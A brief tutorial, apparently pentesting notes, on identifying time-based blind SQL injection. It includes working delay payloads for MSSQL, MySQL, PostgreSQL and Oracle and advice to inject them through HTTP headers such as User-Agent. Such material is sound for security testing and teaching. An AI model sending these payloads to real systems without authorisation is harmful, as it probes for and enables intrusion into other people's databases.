# Identifying Time-based SQLi

## 1. Concept

When there is no observable boolean signal (identical responses either way), use time-based inference: make the server wait when a condition is true, and measure the response time.

---

## 2. Testing the Headers

When a page has no visible input, test the HTTP headers. Check custom headers first, then common ones such as Host, User-Agent and X-Forwarded-For. Inject an unconditional delay and watch the response time.

```sql
';WAITFOR DELAY '0:0:10'--
```

WAITFOR blocks the query for the given time. A 10-second delay, confirmed against a fast control request, proves the injection (e.g. in the User-Agent header).

---

## 3. Payloads by DBMS

```sql
-- MSSQL
WAITFOR DELAY '0:0:10'

-- MySQL / MariaDB
AND (SELECT SLEEP(10) FROM dual WHERE database() LIKE '%')

-- PostgreSQL
|| (SELECT 1 FROM PG_SLEEP(10))

-- Oracle
AND 1234=DBMS_PIPE.RECEIVE_MESSAGE('RaNdStR',10)
```
